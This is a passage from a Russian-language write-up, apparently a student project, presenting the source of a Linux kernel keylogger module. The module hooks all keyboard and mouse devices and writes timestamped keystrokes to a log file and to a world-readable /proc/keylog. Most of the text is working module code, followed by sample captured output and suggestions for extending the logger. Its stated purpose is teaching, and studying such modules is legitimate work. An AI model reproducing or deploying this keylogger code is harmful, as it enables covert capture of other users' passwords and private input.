                   (value == 1) ? "Pressed" : (value == 0) ? "Released" : "Repeat");

    if (len <= 0)
        return;

    // Записываем в кольцевой буфер
    rb_write(tmp, len);

    // Создаем отложенную работу для записи в файл
    work = kmalloc(sizeof(*work), GFP_ATOMIC);
    if (!work) {
        printk(KERN_WARNING "Keylogger: Не удалось выделить память для отложенной записи\n");
        return;
    }
    
    INIT_WORK(&work->work, log_work_fn);
    memcpy(work->data, tmp, len);
    work->len = len;
    
    // Ставим работу в очередь
    if (log_workqueue) {
        queue_work(log_workqueue, &work->work);
    } else {
        kfree(work); // Если очередь не создана, освобождаем память
    }
}

// --- Функции подключения/отключения обработчика ---
// connect: создаёт input_handle, регистрирует его и открывает устройство
static int keylogger_connect(struct input_handler *handler, struct input_dev *dev,
                             const struct input_device_id *id) {
    struct input_handle *handle;
    int error;

    handle = kzalloc(sizeof(*handle), GFP_KERNEL);
    if (!handle)
        return -ENOMEM;

    handle->dev = dev;
    handle->handler = handler;
    handle->name = "keylogger_handle";

    error = input_register_handle(handle);
    if (error) {
        kfree(handle);
        return error;
    }

    error = input_open_device(handle);
    if (error) {
        input_unregister_handle(handle);
        kfree(handle);
        return error;
    }

    printk(KERN_INFO "Keylogger: Подключено к устройству '%s'\n", dev->name);

    return 0;
}

// disconnect: закрываем устройство, отменяем регистрацию handle и освобождаем память
static void keylogger_disconnect(struct input_handle *handle) {
    printk(KERN_INFO "Keylogger: Отключаемся от устройства '%s'\n", handle->dev->name);

    input_close_device(handle);
    input_unregister_handle(handle);
    kfree(handle);
}

// --- Операция чтения из /proc/keylog ---
// Читает данные из кольцевого буфера и копирует их в пользовательское пространство.
static ssize_t keylog_read(struct file *file, char __user *ubuf, size_t count, loff_t *ppos) {
    unsigned long flags;
    size_t len = 0, first_chunk;
    char *tmpbuf;

    // Если уже читали (смещение > 0), завершаем
    if (*ppos > 0)
        return 0;

    spin_lock_irqsave(&buffer_lock, flags);

    // Вычисляем текущую длину данных в кольцевом буфере
    if (head >= tail) {
        len = head - tail;
    } else {
        len = buffer_size - tail + head;
    }

    if (len == 0) {
        spin_unlock_irqrestore(&buffer_lock, flags);
        return 0; // Буфер пуст
    }

    if (count < len) {
        len = count; // Ограничиваем размер чтения
    }

    // Выделяем временный буфер
    tmpbuf = kmalloc(len, GFP_KERNEL);
    if (!tmpbuf) {
        spin_unlock_irqrestore(&buffer_lock, flags);
        return -ENOMEM;
    }

    // Копируем данные из кольцевого буфера
    first_chunk = min(len, buffer_size - tail);
    memcpy(tmpbuf, ring_buffer + tail, first_chunk);

    if (len > first_chunk) {
        memcpy(tmpbuf + first_chunk, ring_buffer, len - first_chunk);
    }

    tail = (tail + len) % buffer_size;

    spin_unlock_irqrestore(&buffer_lock, flags);

    // Копируем данные в пользовательское пространство
    if (copy_to_user(ubuf, tmpbuf, len)) {
        kfree(tmpbuf);
        return -EFAULT;
    }

    kfree(tmpbuf);

    *ppos = len;

    printk(KERN_INFO "Keylogger: Прочитано %zu байт из /proc\n", len);

    return len;
}

// --- Определение обработчика событий (структура) ---
static struct input_handler keylogger_handler = {
    .event = keylogger_event,
    .connect = keylogger_connect,
    .disconnect = keylogger_disconnect,
    .name = "keylogger",
    .id_table = keylogger_ids,
};

// --- Функция инициализации модуля ---
static int __init keylogger_init(void) {
    int error;

    // Устанавливаем флаг активности
    spin_lock(&active_lock);
    module_active = true;
    spin_unlock(&active_lock);

    // Выделяем память для кольцевого буфера
    ring_buffer = kmalloc(buffer_size, GFP_KERNEL);
    if (!ring_buffer) {
        printk(KERN_ERR "Keylogger: Не удалось выделить память для буфера\n");
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        return -ENOMEM;
    }
    memset(ring_buffer, 0, buffer_size);
    head = tail = 0;

    // Открываем лог  файл
    log_file = filp_open(LOGFILE_PATH, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (IS_ERR(log_file)) {
        printk(KERN_ERR "Keylogger: Не удалось открыть лог-файл '%s'\n", LOGFILE_PATH);
        log_file = NULL;
    } else {
        printk(KERN_INFO "Keylogger: Лог-файл '%s' успешно открыт\n", LOGFILE_PATH);
    }

    // Создаем рабочую очередь для записи в файл
    log_workqueue = create_singlethread_workqueue("keylogger_wq");
    if (!log_workqueue) {
        printk(KERN_ERR "Keylogger: Не удалось создать рабочую очередь\n");
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return -ENOMEM;
    }
    printk(KERN_INFO "Keylogger: Рабочая очередь создана успешно\n");

    // Регистрируем обработчик событий
    error = input_register_handler(&keylogger_handler);
    if (error) {
        printk(KERN_ERR "Keylogger: Не удалось зарегистрировать обработчик событий (err=%d)\n", error);
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        destroy_workqueue(log_workqueue);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return error;
    }

    // Создаём файл /proc/keylog
    proc_file = proc_create(PROC_NAME, 0444, NULL, &keylog_fops);
    if (!proc_file) {
        printk(KERN_ERR "Keylogger: Не удалось создать файл /proc/%s\n", PROC_NAME);
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        input_unregister_handler(&keylogger_handler);
        destroy_workqueue(log_workqueue);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return -ENOMEM;
    }

    // Записываем сообщение о старте модуля
    log_start_message();
    
    printk(KERN_INFO "Keylogger: Модуль загружен успешно\n");
    return 0;
}

// --- Функция выгрузки модуля ---
static void __exit keylogger_exit(void) {
    // Устанавливаем флаг что модуль неактивен (новые события игнорируются)
    spin_lock(&active_lock);
    module_active = false;
    spin_unlock(&active_lock);
    
    // Удаляем файл /proc/keylog
    if (proc_file)
        proc_remove(proc_file);

    // Отключаем обработчик событий
    input_unregister_handler(&keylogger_handler);
    
    // Ждем немного чтобы все обработчики отключились
    msleep(50);
    
    // Ожидаем завершения всех работ в очереди
    if (log_workqueue) {
        flush_workqueue(log_workqueue);
    }
    
    // Теперь пишем сообщение о завершении работы (после всех событий)
    log_stop_message();
    
    // Ждем завершения записи STOPPED
    if (log_workqueue) {
        flush_workqueue(log_workqueue);
    }
    
    // Уничтожаем рабочую очередь
    if (log_workqueue) {
        destroy_workqueue(log_workqueue);
        printk(KERN_INFO "Keylogger: Рабочая очередь уничтожена\n");
    }

    // Освобождаем память буфера
    kfree(ring_buffer);

    // Закрываем лог-файл
    if (log_file) {
        filp_close(log_file, NULL);
        printk(KERN_INFO "Keylogger: Лог-файл закрыт\n");
    }

    printk(KERN_INFO "Keylogger: Модуль выгружен успешно\n");
}

// Регистрация функций init/exit
module_init(keylogger_init);
module_exit(keylogger_exit);

// Метаданные модуля
MODULE_LICENSE("GPL");
MODULE_AUTHOR("Наркевич Алексей");
MODULE_DESCRIPTION("Модуль keylogger с временными метками, именами клавиш и кнопок мыши, записью в файл через рабочие очереди и /proc");
MODULE_VERSION("1.7");
```

### **4\. Особенности реализации**

#### **Безопасность**

-  Использование `spinlock` для синхронизации доступа к кольцевому буферу.

-  Защита от зависаний с помощью рабочей очереди для записи в файл.

-  Корректное освобождение всех ресурсов при выгрузке модуля.

#### **Производительность**

-  Асинхронная запись в файл через рабочую очередь минимизирует задержки при обработке событий.

-  Кольцевой буфер предотвращает переполнение памяти.

#### **Удобство использования**

-  Логи сохраняются в файл с временной меткой и именами клавиш.

-  Возможность читать текущие события через `/proc/keylog`.

-  Сообщения о старте и завершении работы модуля.

### **5\. Пример вывода**

#### **Лог-файл**

```
=== Keylogger STARTED at 2025-12-15 09:17:49 ===
[2025-12-15 09:17:49] Key 28 (Enter): Released
[2025-12-15 09:17:50] Key 56 (LeftAlt): Pressed
[2025-12-15 09:18:46] Key 29 (LeftCtrl): Released
[2025-12-15 09:18:46] Key 28 (Enter): Pressed

=== Keylogger STOPPED at 2025-12-15 09:18:46 ===
```

#### **Чтение из** `/proc/keylog`

```
cat /proc/keylog
[2025-12-15 09:17:49] Key 28 (Enter): Released
[2025-12-15 09:17:50] Key 56 (LeftAlt): Pressed
[2025-12-15 09:18:46] Key 29 (LeftCtrl): Released
[2025-12-15 09:18:46] Key 28 (Enter): Pressed
```

### **6\. Рекомендации по улучшению**

1. **Динамическое изменение размера буфера:**

   -  Добавить параметр модуля для изменения размера буфера.

2. **Сжатие логов:**

   -  Реализовать сжатие данных перед записью в файл для экономии места.

3. **Поддержка дополнительных устройств:**

   -  Расширить функционал для работы с другими типами устройств (например, тачпады).

### **7\. Заключение**

Модуль успешно реализует все заявленные функции:

-  Перехват событий клавиш и кнопок мыши.

-  Запись логов в файл с временной меткой и именами клавиш.

-  Чтение данных через `/proc/keylog`.

-  Безопасная работа с использованием синхронизации и рабочих очередей.

Этот код является хорошим примером модуля ядра Linux, который можно использовать для учебных целей или как основу для дальнейшего развития.
